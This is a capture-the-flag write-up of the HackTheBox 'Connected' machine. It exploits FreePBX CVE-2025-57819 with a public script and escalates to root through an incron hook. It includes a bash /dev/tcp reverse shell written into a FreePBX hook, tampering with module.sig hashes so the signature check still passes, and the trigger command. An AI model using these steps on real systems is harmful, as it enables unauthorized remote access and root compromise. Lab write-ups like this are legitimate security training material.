# Connected — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20RCE%20%7C%20LPE-red)

---

## Overview

This CTF involves a **FreePBX CVE** and an **Inotify Cron (incron)** privilege escalation.

- **CVE-2025-57819** — insufficient data sanitization that allows for remote code execution.
- **incron** — monitors filesystem events and triggers code execution when changes are detected.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="connected.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # initial reverse shell port
export LPORT2="5555"                  # root reverse shell port
```

---


---

## 1. Recon

Start with an `nmap` scan:

```bash
nmap "$TARGET_IP" -sV -sC
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-30 19:18 -0500
Nmap scan report for <TARGET_IP>
Host is up (0.081s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http    Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open  http    Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
```

There is a service running on port 80 — add the target to the hosts file:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

At the bottom of the page, the site is running **FreePBX version 16.0.40.7**. A web search shows this version is vulnerable to **CVE-2025-57819**.

---

## 2. Exploit

### 2.1 — Get the Exploit Script

```bash
git clone https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
cd FreePBX-CVE-2025-57819-RCE
```

### 2.2 — Run the Exploit

Include the `--http` flag and your VPN IP:

```bash
./exploit.py --rhost "$HOST" --rport 80 --http --lhost "$LHOST" --lport "$LPORT"
```

> This may fail to connect — if so, try it again.

---

## 3. User Flag

Once in the system:

```bash
cat /home/asterisk/user.txt
```

```text
<USER_FLAG>
```

---

## 4. Privilege Escalation

Look around the **incron** directory for interesting files:

```bash
cat /etc/incron.d/sysadmin
```

```text
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

Inspect the handler:

```bash
file /usr/bin/sysadmin_manager
ls -l  /usr/bin/sysadmin_manager
file /var/spool/asterisk/incron
```

```text
/usr/bin/sysadmin_manager: PHP script, ASCII text executable
-rwxr-xr-x. 1 root root 6403 Apr 15  2021 /usr/bin/sysadmin_manager
/var/spool/asterisk/incron: directory
```

**What this means:** `sysadmin_manager` watches `/var/spool/asterisk/incron` for changes. When a modification happens, the filename is passed to `sysadmin_manager`, which executes with **root permissions** — a clear path to privilege escalation.

`sysadmin_manager` parses the filename into two parts:

- **Module:** `ucp` (User Control Panel)
- **Hook:** `logrotate`

Then it locates the corresponding script at `/var/www/html/admin/modules/ucp/hooks/` and executes it.

### 4.1 — Check for Writable Hooks

```bash
ls -la /var/www/html/admin/modules/ucp/hooks/
```

```text
-rw-r--r--   1 asterisk asterisk 12288 Jul 31 04:50 .logrotate.swp
-rwxr-xr-x.  1 asterisk asterisk    54 Jul 31 05:12 logrotate
```

We have write permission on `logrotate`.

### 4.2 — Overwrite `logrotate`

Check which ports are currently in use first:

```bash
ss -ntlp
```

Overwrite the file with a reverse shell:

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/'"$LHOST"'/'"$LPORT2"' 0>&1' \
  > /var/www/html/admin/modules/ucp/hooks/logrotate
```

### 4.3 — Update the Hash in `module.sig`

Changing the file breaks the expected hash:

```bash
cat /var/www/html/admin/modules/ucp/module.sig | grep logrotate
```

Fortunately, `module.sig` is writable too:

```bash
ls -l /var/www/html/admin/modules/ucp/module.sig
```

Compute the new hash:

```bash
hash=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}'); echo $hash
```

Patch the signature file:

```bash
sed -i "s|hooks/logrotate = .*|hooks/logrotate = $hash|" \
  /var/www/html/admin/modules/ucp/module.sig
```

Verify it matches:

```bash
cat /var/www/html/admin/modules/ucp/module.sig | grep logrotate
echo $hash
```

### 4.4 — Trigger the Hook

Set up a listener on the attacker host:

```bash
nc -nvlp "$LPORT2"
```

Trigger the `logrotate` hook via incron:

```bash
touch /var/spool/asterisk/incron/ucp.logrotate
```

---

## 5. Root Flag

Back on the listener you should now have a **root shell** — grab the flag:

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

#
